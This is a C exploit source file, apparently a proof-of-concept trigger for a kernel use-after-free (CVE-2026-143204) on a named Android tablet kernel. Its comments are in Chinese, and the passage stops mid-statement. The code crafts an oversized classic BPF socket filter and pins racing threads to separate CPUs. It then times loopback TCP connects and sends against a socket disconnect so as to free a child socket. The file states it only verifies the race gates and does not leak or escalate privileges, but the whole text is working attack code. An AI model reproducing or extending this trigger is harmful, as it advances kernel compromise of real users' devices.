// CVE-2026-143204 P0 最小触发：阶段 1-2（换角色 + free child）
// 目标：Xiaomi Pad 7S Pro 12.5 (violin), 6.18.21-android17 (aarch64)
// 仅验证 distinct 三重 gate 能过：不泄漏、不占位、不提权。

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/futex.h>
#include <linux/sock_diag.h>
#include <linux/tcp.h>
#include <net/if.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef BPF_MAXINSNS
#define BPF_MAXINSNS 4096
#endif
#ifndef IPV6_MINHOPCOUNT
#define IPV6_MINHOPCOUNT 73
#endif

#define CBPF_HOT_INSNS 4082U
#define LOST_LEN 96U
#define OOO_LEN 64U
#define CONNECT_TIMEOUT_MS 500U
#define BARRIER_TIMEOUT_MS 2000U
#define GLOBAL_RUNTIME_SEC 300U

#define DISTINCT_MAX_ATTEMPTS 32U
#define DISTINCT_DEFAULT_ATTEMPTS 8U
#define DISTINCT_DEFAULT_DELAY_US 8U
#define DISTINCT_DEFAULT_LEAD_NS 10000U
#define DISTINCT_DEFAULT_Q_LAG_NS 0U
#define DISTINCT_DEFAULT_V_LAG_NS 0U
#define DISTINCT_PAY_OFFSETS 3900U
#define DISTINCT_BASE_PORT 20000U
#define DISTINCT_PORT_GAP 4096U
#define DISTINCT_FAST_CONNECTS 128U
#define DISTINCT_RETAIN_TIMEOUT_MS 65000
#define DISTINCT_MAX_X_DIVS 134U
#define DISTINCT_DEFAULT_X_DIVS 95U

static uint64_t global_deadline_ns;
static volatile sig_atomic_t interrupted;

static inline void cpu_relax_local(void)
{
#if defined(__x86_64__) || defined(__i386__)
	__asm__ __volatile__("pause" ::: "memory");
#else
	atomic_signal_fence(memory_order_seq_cst);
#endif
}

static uint64_t monotonic_ns(void)
{
	struct timespec now;

	if (clock_gettime(CLOCK_MONOTONIC, &now) != 0) {
		perror("clock_gettime");
		exit(EXIT_FAILURE);
	}
	return (uint64_t)now.tv_sec * UINT64_C(1000000000) +
	       (uint64_t)now.tv_nsec;
}

static uint64_t deadline_after_ms(unsigned int milliseconds)
{
	uint64_t local = monotonic_ns() +
		(uint64_t)milliseconds * UINT64_C(1000000);

	return local < global_deadline_ns ? local : global_deadline_ns;
}

static bool stopping(void)
{
	return interrupted != 0 || monotonic_ns() >= global_deadline_ns;
}

static void signal_handler(int signal_number)
{
	(void)signal_number;
	interrupted = 1;
}

static void install_signal_handlers(void)
{
	struct sigaction action;

	memset(&action, 0, sizeof(action));
	action.sa_handler = signal_handler;
	sigemptyset(&action.sa_mask);
	if (sigaction(SIGALRM, &action, NULL) != 0 ||
	    sigaction(SIGINT, &action, NULL) != 0 ||
	    sigaction(SIGTERM, &action, NULL) != 0) {
		perror("sigaction");
		exit(EXIT_FAILURE);
	}
	action.sa_handler = SIG_IGN;
	if (sigaction(SIGPIPE, &action, NULL) != 0) {
		perror("sigaction");
		exit(EXIT_FAILURE);
	}
}

static int pin_current_thread(int cpu)
{
	cpu_set_t set;

	if (cpu < 0)
		return EINVAL;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set) != 0)
		return errno;
	return 0;
}

static struct sock_filter filter_instruction(uint16_t code, uint8_t jt,
					      uint8_t jf, uint32_t k)
{
	struct sock_filter instruction;

	instruction.code = code;
	instruction.jt = jt;
	instruction.jf = jf;
	instruction.k = k;
	return instruction;
}

static int attach_hot_filter(int descriptor,
			     const struct sock_filter *filter)
{
	struct sock_fprog program = {
		.len = (unsigned short)BPF_MAXINSNS,
		.filter = (struct sock_filter *)(uintptr_t)filter,
	};

	if (setsockopt(descriptor, SOL_SOCKET, SO_ATTACH_FILTER, &program,
		       sizeof(program)) != 0)
		return errno;
	return 0;
}

static int set_integer_option(int descriptor, int level, int option,
			      int value)
{
	if (setsockopt(descriptor, level, option, &value, sizeof(value)) != 0)
		return errno;
	return 0;
}

static int connect_until(int descriptor, const struct sockaddr *address,
			 socklen_t address_length, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int result = connect(descriptor, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (++attempts >= 128U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd poll_descriptor = {
			.fd = descriptor,
			.events = POLLOUT,
		};
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&poll_descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(descriptor, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static int send_once(int descriptor, const void *data, size_t length)
{
	ssize_t sent;

	do {
		sent = send(descriptor, data, length, MSG_DONTWAIT | MSG_NOSIGNAL);
	} while (sent < 0 && errno == EINTR && !stopping());
	if (sent == (ssize_t)length)
		return 0;
	return sent < 0 ? errno : EIO;
}

static void busy_wait_us(unsigned int microseconds)
{
	uint64_t end = monotonic_ns() +
		(uint64_t)microseconds * UINT64_C(1000);

	if (end > global_deadline_ns)
		end = global_deadline_ns;
	while (interrupted == 0 && monotonic_ns() < end)
		cpu_relax_local();
}

static int read_ooo_packets(int descriptor, unsigned int *packets)
{
	struct tcp_info information;
	socklen_t size = sizeof(information);

	memset(&information, 0, sizeof(information));
	if (getsockopt(descriptor, IPPROTO_TCP, TCP_INFO, &information,
		       &size) != 0)
		return errno;
	*packets = information.tcpi_rcv_ooopack;
	return 0;
}

static int read_socket_meminfo(int descriptor, unsigned int *rmem_bytes,
			       unsigned int *backlog_bytes)
{
	uint32_t information[SK_MEMINFO_VARS];
	socklen_t size = sizeof(information);

	memset(information, 0, sizeof(information));
	if (getsockopt(descriptor, SOL_SOCKET, SO_MEMINFO, information,
		       &size) != 0)
		return errno;
	if (size < (SK_MEMINFO_BACKLOG + 1U) * sizeof(information[0]))
		return EPROTO;
	*rmem_bytes = information[SK_MEMINFO_RMEM_ALLOC];
	*backlog_bytes = information[SK_MEMINFO_BACKLOG];
	return 0;
}

static int distinct_futex_wait(atomic_int *word, int expected)
{
	struct timespec timeout = { .tv_sec = 0, .tv_nsec = 10000000 };
	int *address = (int *)(void *)word;

	if (syscall(SYS_futex, address, FUTEX_WAIT_PRIVATE, expected, &timeout,
		    NULL, 0) == 0)
		return 0;
	if (errno == EAGAIN || errno == EINTR || errno == ETIMEDOUT)
		return 0;
	return errno;
}

static void distinct_futex_wake(atomic_int *word)
{
	int *address = (int *)(void *)word;

	(void)syscall(SYS_futex, address, FUTEX_WAKE_PRIVATE, INT_MAX, NULL,
		      NULL, 0);
}

static bool distinct_wait_nonzero(atomic_int *word, uint64_t deadline_ns)
{
	while (atomic_load_explicit(word, memory_order_acquire) == 0) {
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static void distinct_choose_cpus(int *old_cpu, int *morph_cpu,
				 int *v_cpu, int *q_cpu,
				 unsigned int *count)
{
	cpu_set_t allowed;
	int cpu;

	*old_cpu = -1;
	*morph_cpu = -1;
	*v_cpu = -1;
	*q_cpu = -1;
	*count = 0;
	CPU_ZERO(&allowed);
	if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0)
		return;
	for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
		if (!CPU_ISSET(cpu, &allowed))
			continue;
		if (*old_cpu < 0)
			*old_cpu = cpu;
		else if (*morph_cpu < 0)
			*morph_cpu = cpu;
		else if (*v_cpu < 0)
			*v_cpu = cpu;
		else if (*q_cpu < 0)
			*q_cpu = cpu;
		(*count)++;
	}
}

static struct sock_filter *distinct_build_hot_filter(unsigned int x_divs)
{
	struct sock_filter *program;
	size_t index = 0;
	size_t jump_over_hot;
	size_t classifier;
	unsigned int remaining;
	unsigned int i;

	program = calloc(BPF_MAXINSNS, sizeof(*program));
	if (program == NULL)
		return NULL;
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_ABS,
						  0, 0, 12);
	program[index++] = filter_instruction(BPF_ALU | BPF_RSH | BPF_K,
						  0, 0, 4);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 2);
	program[index++] = filter_instruction(BPF_MISC | BPF_TAX, 0, 0, 0);
	program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_LEN,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JGT | BPF_X,
						  1, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  1, 0, (uint32_t)'P');
	jump_over_hot = index++;

	remaining = CBPF_HOT_INSNS - 1U;
	for (i = 0; i < DISTINCT_PAY_OFFSETS; i++)
		program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_ABS,
							  0, 0, SKF_AD_OFF +
							  SKF_AD_PAY_OFFSET);
	remaining -= DISTINCT_PAY_OFFSETS;
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	remaining--;
	if (x_divs != 0U) {
		program[index++] = filter_instruction(BPF_LDX | BPF_IMM,
						  0, 0, 1);
		remaining--;
		for (i = 0; i < x_divs; i++)
			program[index++] = filter_instruction(
				BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
		remaining -= x_divs;
	}
	for (i = 0; i < remaining; i++)
		program[index++] = filter_instruction(BPF_ALU | BPF_MOD | BPF_K,
							  0, 0, UINT32_MAX);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 16);
	program[index++] = filter_instruction(BPF_RET | BPF_A, 0, 0, 0);

	classifier = index;
	if (classifier <= jump_over_hot + 1U ||
	    classifier - jump_over_hot - 1U > UINT32_MAX)
		goto malformed;
	program[jump_over_hot] = filter_instruction(BPF_JMP | BPF_JA, 0, 0,
		(uint32_t)(classifier - jump_over_hot - 1U));
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  0, 1, (uint32_t)'L');
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	if (index != BPF_MAXINSNS)
		goto malformed;
	return program;

malformed:
	free(program);
	errno = EINVAL;
	return NULL;
}

static int distinct_make_victim(const struct sock_filter *filter,
				uint16_t port,
				struct sockaddr_in6 *bound_address)
{
	struct sockaddr_in6 address;
	socklen_t length = sizeof(*bound_address);
	int fd;
	int saved;
	int one = 1;
	int zero = 0;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		saved = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_port = htons(port);
	address.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(fd, 16) != 0) {
		saved = errno;
		goto failure;
	}
	saved = attach_hot_filter(fd, filter);
	if (saved != 0)
		goto failure;
	if (getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		saved = errno;
		goto failure;
	}
	bound_address->sin6_addr = in6addr_loopback;
	return fd;

failure:
	close(fd);
	return -saved;
}

static int distinct_make_q(uint16_t port,
			   struct sockaddr_in6 *bound_address)
{
	socklen_t length = sizeof(*bound_address);
	int fd;
	int one = 1;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	memset(bound_address, 0, sizeof(*bound_address));
	bound_address->sin6_family = AF_INET6;
	bound_address->sin6_port = htons(port);
	bound_address->sin6_addr = in6addr_loopback;
	if (bind(fd, (struct sockaddr *)bound_address,
		 sizeof(*bound_address)) != 0 ||
	    getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	return fd;
}

struct distinct_config {
	unsigned int attempts;
	unsigned int delay_us;
	unsigned int lead_ns;
	unsigned int q_lag_ns;
	unsigned int v_lag_ns;
	unsigned int x_divs;
	unsigned int port_offset;
};

struct distinct_old_arg {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int armed;
	atomic_int done;
	atomic_int error;
	uint64_t armed_ns;
	uint64_t done_ns;
	uint16_t port;
	int cpu;
	int fd;
};

struct distinct_dual_lane {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int done;
	struct sockaddr_in6 destination;
	struct distinct_old_arg *old;
	uint64_t start_ns;
	uint64_t deadline_ns;
	int fd;
	int cpu;
	bool sender;
	bool l_done;
	bool v_done;
	bool l_before_v;
	bool peer_inflight_at_v;
	bool peer_inflight_sampled;
	int first_connect_errno;
	int final_error;
	ssize_t early_l;
	ssize_t early_v;
	ssize_t late_l;
	ssize_t late_v;
	uint64_t connect_start_ns;
	uint64_t connect_return_ns;
	uint64_t connected_ns;
};

struct distinct_race_result {
	int victim_fd;
	int q_fd;
	int old_fd;
	unsigned int attempt;
	unsigned int victim_ooo;
	struct {
		int victim_fd;
		int q_fd;
		int old_fd;
	} held[DISTINCT_MAX_ATTEMPTS];
	unsigned int held_count;
	bool hazardous;
	bool quarantine_required;
};

static _Noreturn void distinct_quarantine(const char *reason, bool success)
{
	alarm(0);
	fprintf(success ? stdout : stderr,
		"QUARANTINE success=%u reason=%s; hazardous descriptors retained\n",
		success ? 1U : 0U, reason);
	for (;;)
		pause();
}

static void distinct_old_init(struct distinct_old_arg *argument,
			      uint16_t port, int cpu)
{
	memset(argument, 0, sizeof(*argument));
	atomic_init(&argument->ready, 0);
	atomic_init(&argument->go, 0);
	atomic_init(&argument->cancel, 0);
	atomic_init(&argument->armed, 0);
	atomic_init(&argument->done, 0);
	atomic_init(&argument->error, 0);
	argument->port = port;
	argument->cpu = cpu;
	argument->fd = -1;
}

static void *distinct_old_thread(void *opaque)
{
	struct distinct_old_arg *argument = opaque;
	struct sockaddr_in6 address;
	int error_number;

	(void)pthread_setname_np(pthread_self(), "distinct-old");
	fprintf(stderr, "OLD_TID=%d\n", (int)syscall(SYS_gettid));
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto failure;
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_addr = in6addr_loopback;
	address.sin6_port = htons(argument->port);
	argument->fd = socket(AF_INET6,
			      SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (argument->fd < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(argument->fd, IPPROTO_TCP,
					  TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = connect_until(argument->fd, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	fprintf(stderr, "OLD_CONNECT_RET=%d\n", error_number);
	if (error_number != 0)
		goto failure;
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	while (atomic_load_explicit(&argument->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&argument->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			error_number = ECANCELED;
			goto failure;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&argument->cancel,
				 memory_order_acquire) != 0) {
		error_number = ECANCELED;
		goto failure;
	}
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	argument->armed_ns = monotonic_ns();
	error_number = send_once(argument->fd, "P", 1);
	fprintf(stderr, "OLD_SEND_RET=%d\n", error_number);
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	argument->done_ns = monotonic_ns();
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;

failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;
}

static void distinct_lane_init(struct distinct_dual_lane *lane, int fd,
			       int cpu, bool sender,
			       const struct sockaddr_in6 *destination,
			       struct distinct_old_arg *old)
{
	memset(lane, 0, sizeof(*lane));
	atomic_init(&lane->ready, 0);
	atomic_init(&lane->go, 0);
	atomic_init(&lane->cancel, 0);
	atomic_init(&lane->done, 0);
	lane->fd = fd;
	lane->cpu = cpu;
	lane->sender = sender;
	lane->destination = *destination;
	lane->old = old;
	lane->early_l = -1;
	lane->early_v = -1;
	lane->late_l = -1;
	lane->late_v = -1;
}

static void distinct_sample_v(struct distinct_dual_lane *lane, ssize_t sent,
			      bool early)
{
	if (early)
		lane->early_v = sent;
	else
		lane->late_v = sent;
	if (sent != (ssize_t)OOO_LEN)
		return;
	lane->v_done = true;
	lane->l_before_v = lane->l_done;
	lane->peer_inflight_at_v =
		atomic_load_explicit(&lane->old->done,
				     memory_order_acquire) == 0;
	lane->peer_inflight_sampled = true;
}

static int distinct_lane_connect_until(int fd,
				       const struct sockaddr *address,
				       socklen_t address_length,
				       uint64_t deadline_ns)
{
	unsigned int fast_attempts = 0;

	for (;;) {
		int result = connect(fd, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (fast_attempts >= DISTINCT_FAST_CONNECTS)
			break;
		fast_attempts++;
		cpu_relax_local();
	}

	for (;;) {
		struct pollfd descriptor = { .fd = fd, .events = POLLOUT };
		uint64_t now = monotonic_ns();
		uint64_t remaining_ns;
		int timeout_ms;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		remaining_ns = deadline_ns - now;
		timeout_ms = (int)((remaining_ns + UINT64_C(999999)) /
				   UINT64_C(1000000));
		if (timeout_ms < 1)
			timeout_ms = 1;
		result = poll(&descriptor, 1, timeout_ms);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static void *distinct_dual_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int result;
	int saved;

	(void)pthread_setname_np(pthread_self(),
				lane->sender ? "distinct-q" : "distinct-v");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	while (!stopping() && monotonic_ns() < lane->start_ns)
		cpu_relax_local();
	lane->connect_start_ns = monotonic_ns();
	result = connect(lane->fd,
			 (const struct sockaddr *)&lane->destination,
			 sizeof(lane->destination));
	saved = result == 0 ? 0 : errno;
	lane->connect_return_ns = monotonic_ns();
	lane->first_connect_errno = saved;
	if (result != 0 && saved != EINPROGRESS && saved != EALREADY &&
	    saved != EINTR && saved != EISCONN) {
		lane->final_error = saved;
		goto out;
	}
	if (lane->sender) {
		lane->early_l = send(lane->fd, lost, sizeof(lost),
				     MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), true);
	}
	lane->final_error = distinct_lane_connect_until(
		lane->fd, (const struct sockaddr *)&lane->destination,
		sizeof(lane->destination), lane->deadline_ns);
	if (lane->final_error != 0)
		goto out;
	lane->connected_ns = monotonic_ns();
	if (lane->sender && !lane->l_done) {
		lane->late_l = send(lane->fd, lost, sizeof(lost),
				    MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->late_l == (ssize_t)sizeof(lost);
	}
	if (lane->sender && lane->l_done && !lane->v_done)
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), false);
	if (lane->sender && (!lane->l_done || !lane->v_done))
		lane->final_error = errno != 0 ? errno : EIO;

out:
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static bool distinct_wait_lanes(struct distinct_dual_lane *v_lane,
				struct distinct_dual_lane *q_lane,
				atomic_int *field_v, atomic_int *field_q,
				uint64_t deadline_ns)
{
	while (atomic_load_explicit(field_v, memory_order_acquire) == 0 ||
	       atomic_load_explicit(field_q, memory_order_acquire) == 0) {
		(void)v_lane;
		(void)q_lane;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static int distinct_run_dual_race(const struct distinct_config *config,
				  const struct sock_filter *filter,
				  int old_cpu, int morph_cpu, int v_cpu,
				  int q_cpu,
				  struct distinct_race_result *result)
{
	unsigned int attempt;

	memset(result, 0, sizeof(*result));
	result->victim_fd = -1;
	result->q_fd = -1;
	result->old_fd = -1;
	for (attempt = 1; attempt <= config->attempts && !stopping(); attempt++) {
		struct sockaddr_in6 victim_address;
		struct sockaddr_in6 q_address;
		struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
		struct distinct_old_arg old;
		struct distinct_dual_lane v_lane;
		struct distinct_dual_lane q_lane;
		pthread_t old_thread_id;
		pthread_t v_thread_id;
		pthread_t q_thread_id;
		uint64_t start_ns;
		uint64_t deadline_ns;
		unsigned int victim_ooo = 0;
		unsigned int victim_ooo_after = 0;
		unsigned int victim_rmem = UINT_MAX;
		unsigned int victim_backlog = UINT_MAX;
		int victim_fd = -1;
		int q_fd = -1;
		int info_error = 0;
		int post_info_error = 0;
		int rmem_error = 0;
		int thread_error;
		bool old_started = false;
		bool v_started = false;
		bool q_started = false;
		bool old_joined = false;
		bool v_joined = false;
		bool q_joined = false;
		bool lanes_ready = false;
		bool lanes_done = false;
		bool morphed = false;
		bool candidate_gate;
		bool root_gate;
		bool usable_gate;
		bool connected;
		uint16_t victim_port = (uint16_t)(DISTINCT_BASE_PORT + config->port_offset +
						   attempt - 1U);
		uint16_t q_port = (uint16_t)(DISTINCT_BASE_PORT +
						DISTINCT_PORT_GAP + config->port_offset +
						attempt - 1U);

		if (pin_current_thread(morph_cpu) != 0)
			return EINVAL;
		victim_fd = distinct_make_victim(filter, victim_port,
						 &victim_address);
		if (victim_fd < 0) {
			info_error = -victim_fd;
			printf("STAGE victim_make attempt=%u err=%d\n", attempt,
			       info_error);
			victim_fd = -1;
			goto safe_round_done;
		}
		q_fd = distinct_make_q(q_port, &q_address);
		if (q_fd < 0) {
			info_error = -q_fd;
			printf("STAGE q_make attempt=%u err=%d\n", attempt,
			       info_error);
			q_fd = -1;
			goto safe_round_done;
		}
		distinct_old_init(&old, ntohs(victim_address.sin6_port), old_cpu);
		distinct_lane_init(&v_lane, victim_fd, v_cpu, false, &q_address,
				   &old);
		distinct_lane_init(&q_lane, q_fd, q_cpu, true, &victim_address,
				   &old);
		thread_error = pthread_create(&v_thread_id, NULL,
					      distinct_dual_thread, &v_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			printf("STAGE v_thread attempt=%u err=%d\n", attempt,
			       info_error);
			goto safe_round_done;
		}
		v_started = true;
		thread_error = pthread_create(&q_thread_id, NULL,
					      distinct_dual_thread, &q_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			printf("STAGE q_thread attempt=%u err=%d\n", attempt,
			       info_error);
			goto safe_round_done;
		}
		q_started = true;
		lanes_ready = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.ready, &q_lane.ready,
			deadline_after_ms(BARRIER_TIMEOUT_MS));
		if (!lanes_ready) {
			info_error = ETIMEDOUT;
			printf("STAGE lanes_ready attempt=%u\n", attempt);
			goto safe_round_done;
		}
		thread_error = pthread_create(&old_thread_id, NULL,
					      distinct_old_thread, &old);
		if (thread_error != 0) {
			info_error = thread_error;
			printf("STAGE old_thread attempt=%u err=%d\n", attempt,
			       info_error);
			goto safe_round_done;
		}
		old_started = true;
		if (!distinct_wait_nonzero(&old.ready,
					   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
		    atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
			info_error = atomic_load_explicit(&old.error,
						  memory_order_acquire);
			printf("STAGE old_ready attempt=%u err=%d\n",
			       attempt, info_error);
			if (info_error == 0)
				info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		atomic_store_explicit(&old.go, 1, memory_order_release);
		if (!distinct_wait_nonzero(&old.armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			printf("STAGE old_armed attempt=%u\n", attempt);
			goto safe_round_done;
		}
		uint64_t armed_seen_ns = monotonic_ns();
		busy_wait_us(config->delay_us);
		if (connect(victim_fd, &unspecified, sizeof(unspecified)) != 0) {
			info_error = errno;
			printf("MORPH_CONNECT_FAIL attempt=%u errno=%d\n",
			       attempt, info_error);
			goto safe_round_done;
		}
		uint64_t morphed_ns = monotonic_ns();
		morphed = true;
		result->quarantine_required = true;
		start_ns = monotonic_ns() + config->lead_ns;
		deadline_ns = deadline_after_ms(CONNECT_TIMEOUT_MS);
		v_lane.start_ns = start_ns + config->v_lag_ns;
		q_lane.start_ns = start_ns + config->q_lag_ns;
		v_lane.deadline_ns = deadline_ns;
		q_lane.deadline_ns = deadline_ns;
		atomic_store_explicit(&v_lane.go, 1, memory_order_release);
		atomic_store_explicit(&q_lane.go, 1, memory_order_release);
		lanes_done = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.done, &q_lane.done,
			deadline_ns);
		uint64_t lanes_done_ns = monotonic_ns();
		if (!lanes_done) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
		}
		(void)pthread_join(v_thread_id, NULL);
		v_joined = true;
		(void)pthread_join(q_thread_id, NULL);
		q_joined = true;
		info_error = read_ooo_packets(victim_fd, &victim_ooo);
		candidate_gate = q_lane.v_done &&
			q_lane.peer_inflight_sampled &&
			q_lane.peer_inflight_at_v && victim_ooo != 0U;
		connected = v_lane.final_error == 0 && q_lane.final_error == 0;
		usable_gate = candidate_gate && connected && q_lane.l_before_v;
		printf("ATTEMPT %u delay=%u ooo=%u v_done=%d sampled=%d inflight=%d l_before_v=%d v_err=%d q_err=%d cand=%d conn=%d usable=%d olderr=%d\n",
		       attempt, config->delay_us, victim_ooo,
		       (int)q_lane.v_done, (int)q_lane.peer_inflight_sampled,
		       (int)q_lane.peer_inflight_at_v, (int)q_lane.l_before_v,
		       v_lane.final_error, q_lane.final_error,
		       (int)candidate_gate, (int)connected, (int)usable_gate,
		       atomic_load_explicit(&old.error, memory_order_acquire));
		printf("TIMING %u arm2morph=%lld vstart=%lld qstart=%lld vret=%lld qret=%lld olddone=%lld end=%lld\n",
		       attempt,
		       (long long)(morphed_ns - armed_seen_ns),
		       v_lane.connect_start_ns ? (long long)(v_lane.connect_start_ns - armed_seen_ns) : -1LL,
